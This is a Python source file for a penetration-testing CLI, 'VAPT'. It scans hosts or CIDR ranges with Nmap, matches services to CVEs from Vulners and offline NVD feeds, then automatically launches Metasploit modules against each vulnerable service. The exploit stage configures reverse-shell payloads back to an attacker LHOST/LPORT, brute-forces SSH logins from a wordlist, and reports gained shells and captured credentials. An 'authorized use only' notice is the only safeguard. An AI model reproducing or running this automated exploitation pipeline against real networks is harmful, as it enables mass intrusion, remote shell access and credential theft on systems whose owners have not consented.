#!/usr/bin/env python3
"""
========================================================================
VAPT - COMBINED VULNERABILITY ASSESSMENT + EXPLOIT CLI
========================================================================

Merges two previously separate Flask services into one command-line tool:

  1. networkscan.py  -> Nmap + Vulners NSE + offline NVD feed matching
  2. xploit.py       -> Metasploit-driven auto-exploitation

Usage:
    python3 vapt.py <target> [options]

Examples:
    python3 vapt.py 10.10.10.1/24
    python3 vapt.py 10.10.10.5
    python3 vapt.py 10.10.10.1/24 --scan-only
    python3 vapt.py 10.10.10.1/24 --lhost 10.10.10.200 --lport 4444

Pipeline:
    target -> run_nmap -> parse_nmap (scan report)
           -> exploit_agent (per vulnerable service, Metasploit)
           -> merged report saved to results/scan_result.json

Folder layout (all paths relative to this file):
    vapt/
    |- vapt.py
    |- exploit.csv.json      <- exploit DB (CVE -> Metasploit module/payloads)
    |- feed/                 <- offline NVD JSON feeds
    |- database/
    |   |- pass.txt          <- credential wordlist (USER_FILE + PASS_FILE)
    |- results/
        |- scan_result.json  <- final merged output

Env overrides (optional, e.g. via a .env file next to this script):
    FEED_DIR, EXPLOIT_DATA, USER_PASS, LPORT, STRICT_MODE

Platform:
    Original code ran on Windows. This version is cross-platform and
    tuned for Ubuntu. Binaries (nmap, msfconsole) are located via PATH.
    If msfconsole / exploit DB / creds are missing, exploitation is
    skipped gracefully and a scan-only report is produced.

AUTHORIZED USE ONLY. Run only against hosts/networks you own or are
explicitly permitted to test.
========================================================================
"""

import os
import re
import sys
import json
import socket
import shutil
import random
import argparse
import subprocess
import xml.etree.ElementTree as ET
from datetime import datetime

from packaging.version import Version, InvalidVersion

# optional .env support (safe if python-dotenv missing)
try:
    from dotenv import load_dotenv
    load_dotenv()
except Exception:
    pass


# ==========================================================
# CONFIGURATION  (edit defaults here, or override via env)
# ==========================================================
BASE_DIR = os.path.dirname(os.path.abspath(__file__))


def _resolve_dir(env_val, default_rel):
    """Return an absolute dir path from env or a BASE_DIR-relative default."""
    if env_val:
        p = env_val
        if not os.path.isabs(p):
            p = os.path.join(BASE_DIR, p)
        return os.path.abspath(p)
    return os.path.abspath(os.path.join(BASE_DIR, default_rel))


# NVD offline feeds
FEEDS_DIR = _resolve_dir(os.getenv("FEED_DIR"), "feed")

# CVE -> exploit mapping DB
EXPLOIT_DB = _resolve_dir(os.getenv("EXPLOIT_DATA"), "exploit.csv.json")

# Credential wordlist. "no database -> use the pass file" : one file is
# used for BOTH USER_FILE and PASS_FILE (matches the original xploit.py).
CRED_FILE = _resolve_dir(os.getenv("USER_PASS"), os.path.join("database", "pass.txt"))
USER_LIST = CRED_FILE
PASS_LIST = CRED_FILE

# output
RESULTS_DIR = os.path.abspath(os.path.join(BASE_DIR, "results"))
RESULT_FILE = os.path.join(RESULTS_DIR, "scan_result.json")

LPORT = os.getenv("LPORT", "4444")

# Exact-version matching is optional; NVD entries commonly define version ranges.
STRICT_MODE = os.getenv("STRICT_MODE", "false").strip().lower() in ("1", "true", "yes", "on")

CPE_VENDOR_ALIASES = {
    "vsftpd": {"vsftpd_project"},
}

# MITRE ATT&CK mapping (recon stage, from scan engine)
MITRE_ATTACK = {
    "tactic": "Reconnaissance",
    "tactic_id": "TA0043",
}


# ==========================================================
# SCAN ENGINE  (from networkscan.py)
# ==========================================================
def run_nmap(target, use_vulners=True):
    nmap_bin = shutil.which("nmap")
    if not nmap_bin:
        print("[!] nmap not found in PATH. Install nmap and retry.")
        return None

    cmd = [
        nmap_bin,
        "-Pn",
        "-sV",
        "-T4",
        "-oX", "-",
    ]
    if use_vulners:
        cmd.extend(["--script", "vulners"])
    cmd.extend(target.split(","))

    print(f"[*] Running nmap against {target} ...")
    result = subprocess.run(cmd, capture_output=True, text=True)

    if result.returncode != 0:
        print("Nmap Error:", result.stderr.strip())
        return None

    return result.stdout


def get_local_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
    except Exception:
        ip = "127.0.0.1"
    finally:
        s.close()
    return ip


def get_severity(cvss):
    if cvss is None:
        return "UNKNOWN"
    if cvss >= 9.0:
        return "CRITICAL"
    elif cvss >= 7.0:
        return "HIGH"
    elif cvss >= 4.0:
        return "MEDIUM"
    else:
        return "LOW"


def parse_vulners_tables(port):
    best_vuln = None
    max_cvss = -1

    for table in port.findall(".//table/table"):
        cve_id = None
        cvss = None

        for elem in table.findall("elem"):
            key = elem.attrib.get("key")
            value = elem.text

            if key == "id" and value and "CVE-" in value:
                cve_id = value.split(":")[-1]
            elif key == "cvss":
                try:
                    cvss = float(value)
                except Exception:
                    pass

        if cve_id and cvss is not None:
            if cvss > max_cvss:
                max_cvss = cvss
                best_vuln = {
                    "cve": cve_id,
                    "cvss": cvss,
                    "severity": get_severity(cvss),
                    "nvd_link": f"https://nvd.nist.gov/vuln/detail/{cve_id}",
                }

    return best_vuln


# ---- CPE utilities ----
def convert_to_cpe23(cpe22):
    parts = cpe22.replace("cpe:/", "").split(":")
    while len(parts) < 11:
        parts.append("*")
    return "cpe:2.3:" + ":".join(parts[:11])


def build_cpe23(service, product, version):
    service = (service or "").lower()
    product = (product or "").lower().replace(" ", "_")
    version = (version or "*").strip()
    if not product:
        product = service if service else "*"
    return f"cpe:2.3:a:*:{product}:{version}:*:*:*:*:*:*:*"


def skip_cpe(cpe):
    if not cpe:
        return True
    return (
        cpe.startswith("cpe:2.3:o:linux")
        or cpe.startswith("cpe:2.3:o:microsoft:windows")
    )


def normalize_cpe_pipeline(cpe):
    if not cpe:
        return None
    if cpe.startswith("cpe:/"):
        cpe = convert_to_cpe23(cpe)
    if skip_cpe(cpe):
        return None
    return cpe


# ---- version utilities ----
def clean_version(product, version):
    if not version:
        return ""
    if "openssh" in (product or "").lower():
        return version.split()[0]
    return version.strip()


def safe_version(v):
    try:
        return Version(v)
    except InvalidVersion:
        m = re.match(r"^([0-9]+(\.[0-9]+)*)", v or "")
        if m:
            try:
                return Version(m.group(1))
            except Exception:
                pass
    return None


def parse_cpe(cpe):
    parts = cpe.lower().split(":")
    if len(parts) < 6:
        return None
    return {
        "vendor": parts[3],
        "product": parts[4],
        "version": parts[5],
    }


def version_in_range(version, match):
    target = safe_version(version)
    if not target:
        return False

    checks = [
        ("versionStartIncluding", lambda a, b: a < b),
        ("versionStartExcluding", lambda a, b: a <= b),
        ("versionEndIncluding", lambda a, b: a > b),
        ("versionEndExcluding", lambda a, b: a >= b),
    ]

    for key, comparator in checks:
        if key in match:
            boundary = safe_version(match[key])
            if boundary and comparator(target, boundary):
                return False

    return True


def cpe_matches(input_cpe, match):
    criteria = match.get("criteria", "").lower().split(":")
    if len(criteria) < 6:
        return False
    if criteria[3] != input_cpe["vendor"] and criteria[3] not in CPE_VENDOR_ALIASES.get(input_cpe["vendor"], set()):
        return False
    if criteria[4] != input_cpe["product"]:
        return False

    has_version_bounds = any(k.startswith("version") for k in match)
    if has_version_bounds:
        if STRICT_MODE:
            return False
        return version_in_range(input_cpe["version"], match)

    return criteria[5] == input_cpe["version"]


def extract_cvss(metrics):
    for key in ("cvssMetricV31", "cvssMetricV30"):
        if key in metrics:
            data = metrics[key][0]["cvssData"]
            return data["baseScore"], data["baseSeverity"]
    if "cvssMetricV2" in metrics:
        data = metrics["cvssMetricV2"][0]
        return data["cvssData"]["baseScore"], data["baseSeverity"]
    return "UNKNOWN", "UNKNOWN"


def search_nvd_many(cpes):
    unresolved = {cpe: parse_cpe(cpe) for cpe in set(cpes) if cpe}
    unresolved = {cpe: parsed for cpe, parsed in unresolved.items() if parsed}
    findings = {}
    if not unresolved or not os.path.isdir(FEEDS_DIR):
        return findings

    for filename in sorted(os.listdir(FEEDS_DIR)):
        if not filename.endswith(".json"):
            continue

        filepath = os.path.join(FEEDS_DIR, filename)
        try:
            with open(filepath, encoding="utf-8") as feed_file:
                data = json.load(feed_file)
        except (OSError, json.JSONDecodeError):
            continue

        for vuln in data.get("vulnerabilities", []):
            cve = vuln.get("cve", {})
            for cfg in cve.get("configurations", []):
                for node in cfg.get("nodes", []):
                    for match in node.get("cpeMatch", []):
                        if not match.get("vulnerable"):
                            continue
                        for cpe, input_cpe in tuple(unresolved.items()):
                            if cpe_matches(input_cpe, match):
                                score, severity = extract_cvss(cve.get("metrics", {}))
                                findings[cpe] = {
                                    "cve": cve["id"],
                                    "cvss": score,
                                    "severity": severity,
                                    "nvd_link": f"https://nvd.nist.gov/vuln/detail/{cve['id']}",
                                }
                                del unresolved[cpe]
                        if not unresolved:
                            return findings

    return findings


def parse_nmap(xml_data):
    root = ET.fromstring(xml_data)
    hosts_data = []
    offline_candidates = []

    for host in root.findall("host"):
        status = host.find("status")
        if status is not None and status.attrib.get("state") != "up":
            continue

        addr = host.find("address")
        ip = addr.attrib.get("addr") if addr is not None else "unknown"

        services = []

        for port in host.findall(".//port"):
            state = port.find("state")
            if state is None or state.attrib.get("state") != "open":
                continue

            service = port.find("service")
            port_id = port.attrib.get("portid")
            protocol = port.attrib.get("protocol")

            service_name = service.attrib.get("name", "") if service is not None else ""
            product = service.attrib.get("product", "") if service is not None else ""
            version = service.attrib.get("version", "") if service is not None else ""
            version = clean_version(product, version)

            cpe = ""
            if service is not None:
                cpe_elem = service.find("cpe")
                if cpe_elem is not None and cpe_elem.text:
                    cpe = cpe_elem.text.strip()

            # STEP 1: direct vulners CVE
            best_vuln = parse_vulners_tables(port)
            if best_vuln:
                services.append({
                    "port": port_id,
                    "protocol": protocol,
                    "service": service_name,
                    "product": product,
                    "version": version,
                    "cpe": cpe,
                    "vulnerability": best_vuln,
                    "mitre_attack": MITRE_ATTACK,
                })
                continue

            # STEP 2: build/normalize CPE
            raw_cpe = cpe if cpe else build_cpe23(service_name, product, version)
            final_cpe = normalize_cpe_pipeline(raw_cpe)

            entry = {
                "port": port_id,
                "protocol": protocol,
                "service": service_name,
                "product": product,
                "version": version,
                "cpe": final_cpe,
                "mitre_attack": MITRE_ATTACK,
            }
            if final_cpe:
                offline_candidates.append((entry, final_cpe))
            else:
                entry["status"] = "Vulnerability Not Found"

            services.append(entry)

        hosts_data.append({
            "ip": ip,
            "open_ports": len(services),
            "services": services,
        })

    findings = search_nvd_many(cpe for _, cpe in offline_candidates)
    for entry, cpe in offline_candidates:
        vuln = findings.get(cpe)
        if vuln:
            entry["vulnerability"] = vuln
        else:
            entry["status"] = "Vulnerability Not Found"

    for host in hosts_data:
        host["vulnerabilities"] = sum(1 for service in host["services"] if "vulnerability" in service)

    return hosts_data


def run_scan(target, use_vulners=True):
    """Full scan stage -> returns scan report dict (same shape as old API)."""
    xml_output = run_nmap(target, use_vulners=use_vulners)
    if not xml_output:
        return None

    report = {
        "scan_time": datetime.now().isoformat(),
        "lhost": get_local_ip(),
        "target": target,
        "total_hosts": 0,
        "hosts": [],
    }

    hosts = parse_nmap(xml_output)
    report["hosts"] = hosts
    report["total_hosts"] = len(hosts)
    return report


# ==========================================================
# EXPLOIT ENGINE  (from xploit.py)
# ==========================================================
def load_json(file):
    with open(file, "r", encoding="utf-8") as f:
        return json.load(f)


def find_exploit(target_cve, exploit_db):
    for exp in exploit_db.get("exploits", []):
        cve_list = exp.get("cve", [])
        if isinstance(cve_list, str):
            cve_list = [cve_list]
        if target_cve in cve_list:
            return exp
    return None


def add_mitre_technique_mappings(scan):
    """Attach existing ATT&CK labels without running any exploit modules."""
    try:
        exploit_db = load_json(EXPLOIT_DB)
    except (OSError, json.JSONDecodeError) as error:
        print(f"[!] ATT&CK technique mapping unavailable: {error}")
        return

    for host in scan.get("hosts", []):
        for service in host.get("services", []):
            cve = (service.get("vulnerability") or {}).get("cve")
            if not cve:
                continue
            exploit = find_exploit(cve, exploit_db)
            mapping = exploit.get("mitre_attack_next") if exploit else None
            if isinstance(mapping, dict) and mapping.get("technique") and mapping.get("technique_id"):
                service["mitre_attack_next"] = {
                    "tactic": mapping.get("tactic"),
                    "tactic_id": mapping.get("tactic_id"),
                    "technique": mapping["technique"],
                    "technique_id": mapping["technique_id"],
                }


def run_metasploit(module, target_ip, lhost, lport, port=None, payload=None):
    msf_bin = shutil.which("msfconsole")
    if not msf_bin:
        return "msfconsole not found in PATH"

    print(f"    [*] Trying payload: {payload}")

    script = f"use {module}\n"
    script += f"set RHOSTS {target_ip}\n"

    if port:
        script += f"set RPORT {port}\n"

    # bruteforce payloads
    if payload and ("bruteforce" in payload.lower() or "ssh_login" in module.lower()):
        script += f"set USER_FILE {USER_LIST}\n"
        script += f"set PASS_FILE {PASS_LIST}\n"
        script += "set STOP_ON_SUCCESS true\n"
    # normal payloads
    elif payload:
        script += f"set payload {payload}\n"
        script += f"set LHOST {lhost}\n"
        script += f"set LPORT {lport}\n"

    script += "run\n"
    script += "exit\n"

    try:
        process = subprocess.Popen(
            [msf_bin, "-q"],
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
        )
        output, error = process.communicate(script)
        return output + error
    except Exception as e:
        return str(e)


def parse_result(output):
    if "Command shell session" in output or "Meterpreter session" in output:
        return {
            "success": True,
            "type": "shell",
            "result": "Shell Access Gained",
        }

    creds = []
    for line in output.split("\n"):
        lower = line.lower()
        if (
            "login successful" in lower
            or "credentials found" in lower
            or "successful login" in lower
        ):
            creds.append(line.strip())

    if creds:
        return {
            "success": True,
            "type": "credentials",
            "result": creds,
        }

    return {
        "success": False,
        "type": "failure",
        "result": "Exploit failed",
    }


def exploit_agent(scan):
    """Exploit stage. Takes the scan report, returns merged report."""
    exploit_db = load_json(EXPLOIT_DB)

    lhost = scan.get("lhost", "127.0.0.1")
    lport = scan.get("lport") or str(random.randint(4000, 9000))

    final_output = {
        "target": scan.get("target"),
        "scan_time": scan.get("scan_time"),
        "lhost": lhost,
        "lport": lport,
        "total_hosts": len(scan.get("hosts", [])),
        "hosts": [],
    }

    for host in scan.get("hosts", []):
        host_entry = {
            "ip": host.get("ip"),
            "open_ports": len(host.get("services", [])),
            "vulnerabilities": 0,
            "services": [],
        }

        for service in host.get("services", []):
            vuln = service.get("vulnerability")
            if vuln:
                host_entry["vulnerabilities"] += 1

            mitre_scan = service.get("mitre_attack")
            mitre_db = None

            exploit_output = {
                "module": None,
                "payload": None,
                "type": "none",
                "result": "No exploit attempted",
                "status": None,
            }

            if vuln and vuln.get("cve"):
                target_cve = vuln["cve"]
                exploit = find_exploit(target_cve, exploit_db)

                if exploit:
                    module = exploit.get("exploit_module")
                    mitre_db = exploit.get("mitre_attack_next")

                    payloads = [
                        value
                        for key, value in exploit.items()
                        if key.startswith("payload") and value
                    ]

                    success = False

                    if payloads:
                        for payload in payloads:
                            output = run_metasploit(
                                module,
                                host.get("ip"),
                                lhost,
                                lport,
                                service.get("port"),
                                payload,
                            )
                            result = parse_result(output)

                            if result["success"]:
                                exploit_output = {
                                    "module": module,
                                    "payload": payload,
                                    "type": result["type"],
                                    "result": result["result"],
                                    "status": "Exploit Successful",
                                }
                                success = True
                                break

                        if not success:
                            exploit_output = {
                                "module": module,
                                "payload": None,
                                "type": "failure",
                                "result": "No successful exploitation",
                                "status": "Exploit Failed",
                            }
                    else:
                        exploit_output = {
                            "module": module,
                            "payload": None,
                            "type": "failure",
                            "result": "No payloads available",
                            "status": "Exploit Exists But No Payload",
                        }
                else:
                    exploit_output = {
                        "module": None,
                        "payload": None,
                        "type": "none",
                        "result": "Exploit not available in database",
                        "status": "No Exploit Available",
                    }

            clean_service = {
                "port": service.get("port"),
                "protocol": service.get("protocol"),
                "service": service.get("service"),
                "product": service.get("product"),
                "version": service.get("version"),
                "cpe": service.get("cpe"),
                "vulnerability": vuln,
                "mitre_attack": mitre_scan,
                "mitre_attack_next": mitre_db,
                "exploit": exploit_output,
            }

            host_entry["services"].append(clean_service)

        final_output["hosts"].append(host_entry)

    return final_output


# ==========================================================
# ORCHESTRATION
# ==========================================================
def save_report(report):
    os.makedirs(RESULTS_DIR, exist_ok=True)
    with open(RESULT_FILE, "w", encoding="utf-8") as f:
        json.dump(report, f, indent=4)
    print(f"[+] Report saved: {RESULT_FILE}")


def exploitation_ready():
    """Check exploit prerequisites. Returns (ok, reason)."""
    if not shutil.which("msfconsole"):
        return False, "msfconsole not found in PATH"
    if not os.path.isfile(EXPLOIT_DB):
        return False, f"exploit DB not found: {EXPLOIT_DB}"
    return True, ""


def main():
    parser = argparse.ArgumentParser(
        description="VAPT - combined vulnerability scan + Metasploit exploitation (authorized use only)",
    )
    parser.add_argument("target", help="target IP, host, or CIDR range e.g. 10.10.10.1/24")
    parser.add_argument("--scan-only", action="store_true", help="scan only, skip exploitation")
    parser.add_argument("--no-vulners", action="store_true", help="skip external Vulners NSE lookups")
    parser.add_argument("--lhost", help="attacker LHOST for reverse payloads (default: local IP)")
    parser.add_argument("--lport", help=f"attacker LPORT (default: {LPORT})")
    args = parser.parse_args()

    # ---- SCAN ----
    scan = run_scan(args.target, use_vulners=not args.no_vulners)
    if not scan:
        print("[!] Scan failed. Nothing to do.")
        sys.exit(1)

    total_vulns = sum(h.get("vulnerabilities", 0) for h in scan.get("hosts", []))
    print(f"[+] Scan done: {scan['total_hosts']} host(s) up, {total_vulns} vulnerable service(s).")

    # apply lhost/lport overrides for the exploit stage
    if args.lhost:
        scan["lhost"] = args.lhost
    scan["lport"] = args.lport or LPORT

    # ---- EXPLOIT ----
    if args.scan_only:
        print("[*] --scan-only set. Skipping exploitation.")
        add_mitre_technique_mappings(scan)
        save_report(scan)
        return

    ok, reason = exploitation_ready()
    if not ok:
        print(f"[!] Exploitation skipped: {reason}")
        print("[*] Saving scan-only report.")
        save_report(scan)
        return

    if not os.path.isfile(CRED_FILE):
        print(f"[!] Credential file not found: {CRED_FILE}")
        print("[*] Bruteforce/ssh_login modules will have no wordlist; other exploits still run.")

    print("[*] Starting exploitation stage ...")
    report = exploit_agent(scan)
    save_report(report)
    print("[+] Done.")


if __name__ == "__main__":
    main()
